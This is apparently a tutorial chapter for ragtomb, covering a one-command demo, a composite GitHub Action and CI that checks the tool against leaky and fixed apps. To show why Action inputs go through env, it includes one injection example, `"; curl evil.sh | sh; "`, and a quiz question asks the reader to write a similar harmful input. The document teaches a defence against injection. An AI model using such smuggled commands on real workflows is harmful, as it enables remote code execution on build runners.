# 15 · One command, and a build that fails

Two ways to run ragtomb without a manual: `ragtomb demo` for a person, and the GitHub Action for a build. Read it next to
[demo.py](../src/ragtomb/demo.py), [action.yml](../action.yml) and [ci.yml](../.github/workflows/ci.yml).

## Try it

```sh
uv sync --extra embed --extra whitebox
uv run ragtomb demo            # needs Docker; the first run also downloads images
uv run ragtomb demo --keep     # leave the app running, to ask it things yourself
uv run ragtomb demo --stop
```

## Part 1: a demo in under a minute

A normal run of the example takes minutes, because a careful measurement waits. A demo has to show the same effect
before the reader loses interest. The time goes away in four places:

| What | Normal run | Demo |
|---|---|---|
| Starting Docker and loading the language model | one after the other | **at the same time** |
| Trials | one by one | **all ten together** |
| The index syncs every | 20 s | 5 s |
| Each document is watched for | up to minutes | 16 s |

Nothing is faked. They are real trials with the same code and the same detector. The price is precision: 16 s can show
that a cache has *not* cleared, but not when it will. That is why the table says `> 15 s`.

**Measured on one 10-core Mac: between 39 and 58 s, and up to 110 s when started again right after a run**, because
Docker is still busy cleaning up. It has not been timed on Linux or on a slower laptop.

### Running trials together has a catch

Ten trials put ten similar documents into the app at once. Sometimes one trial's question gets an answer from another
trial's document. ragtomb first read this as "the replica is slow": it asked again, waited longer each time, and
sometimes gave up. But a *wrong* document says nothing about a slow replica. Now the trial moves on to its next question.

### Don't step on anything

The demo uses its own Compose project, on free ports that only this computer can reach. It refuses to start if an old
demo is still there, and removes only its own containers at the end. The app image is tagged with a hash of its code, so
new code never runs against an old image.

## Part 2: the GitHub Action

```yaml
- uses: EricKart/ragtomb@<commit>
  with:
    config: ragtomb.yaml
    slo: "delete.p95 < 60s, revoke.never_cleared == 0"
    trials: "5"
```

It is a **composite action**: a list of shell steps with inputs and outputs. It installs ragtomb, runs it, puts the table
on the summary page and uploads the HTML report. Four details are worth copying.

**1. Inputs go in through `env`.** GitHub replaces `${{ inputs.slo }}` *before* the shell sees the script. An input
like `"; curl evil.sh | sh; "` would then be code. As an environment variable it stays text.

**2. Other people's actions are pinned to a commit.** A tag such as `v7` can be moved to new code by whoever controls
that repo. A commit hash can't.

**3. The report is uploaded even when the build fails.** That is when you need it. `if: always()` does it, and ragtomb's
exit code is passed on afterwards.

**4. The CPU build of torch.** On Linux the normal one brings gigabytes of GPU libraries.

**The report contains the app's answers.** On a public repo, any signed-in user can download it. Test with invented data.

## Part 3: CI that tests the tester

The repo runs its own Action on the demo app, twice:

| App | Must give |
|---|---|
| leaky | exit code 1 **and** every limit FAIL |
| fixed | exit code 0 **and** every limit PASS |

Both halves matter. A tool that always fails would pass the first line, one that never fails the second.

**Why check more than the exit code?** Python also exits with 1 when it crashes. "The leaky job exited with 1, as
expected" would stay green with a ragtomb that can't even start. So CI also reads `report.json`.

**First run, 19 December:** leaky exited with 1 and both limits were FAIL, after 6.5 minutes. Fixed exited with 0 and both were
PASS, after 3.8 minutes. That was one trial per scenario: enough to show that the tool tells the two apart, not enough for
a precise number.

## Check yourself

1. Why does the demo print `> 15 s` and not `never`?
2. What would break if two demos used the same Compose project name?
3. Write an input that does harm if `action.yml` contained `--slo "${{ inputs.slo }}"`.
4. CI is green on leaky and fixed. Name a bug in ragtomb that it would still miss.
5. Why is exit code 2 right, and not 1, when the app under test never started?
